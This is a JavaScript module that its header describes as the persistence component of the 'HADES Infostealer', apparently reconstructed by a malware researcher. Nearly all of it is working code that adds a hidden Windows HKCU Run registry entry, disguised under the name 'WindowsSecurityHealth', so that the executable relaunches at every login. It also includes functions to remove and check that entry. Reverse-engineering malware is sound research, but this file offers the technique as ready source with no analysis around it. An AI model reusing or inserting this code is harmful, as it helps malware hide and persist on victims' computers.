
/**
 * persistence.js
 * HADES Infostealer — Persistence Installation Module
 * Reconstructed from V8 bytecode string extraction (2026-06-21)
 * Researcher: nulled_ash
 *
 * Installs a Run registry key so the malware relaunches on every user login.
 * Uses HKCU (no admin required).
 */

'use strict';
const { execSync } = require('child_process');
const path  = require('path');
const fs    = require('fs');

const RUN_KEY = 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run';
// Name used for the registry value — disguised as a system component
const VALUE_NAME = 'WindowsSecurityHealth';

function installPersistence() {
  const exePath = process.execPath;
  try {
    execSync(
      `reg add "${RUN_KEY}" /v "${VALUE_NAME}" /t REG_SZ /d "${exePath}" /f`,
      { stdio: 'pipe', timeout: 5000, windowsHide: true }
    );
    return true;
  } catch (e) {
    return false;
  }
}

function removePersistence() {
  try {
    execSync(
      `reg delete "${RUN_KEY}" /v "${VALUE_NAME}" /f`,
      { stdio: 'pipe', timeout: 5000, windowsHide: true }
    );
    return true;
  } catch (_) {
    return false;
  }
}

function isPersistent() {
  try {
    execSync(
      `reg query "${RUN_KEY}" /v "${VALUE_NAME}"`,
      { stdio: 'pipe', timeout: 3000 }
    );
    return true;
  } catch (_) {
    return false;
  }
}

module.exports = { installPersistence, removePersistence, isPersistent, RUN_KEY, VALUE_NAME };
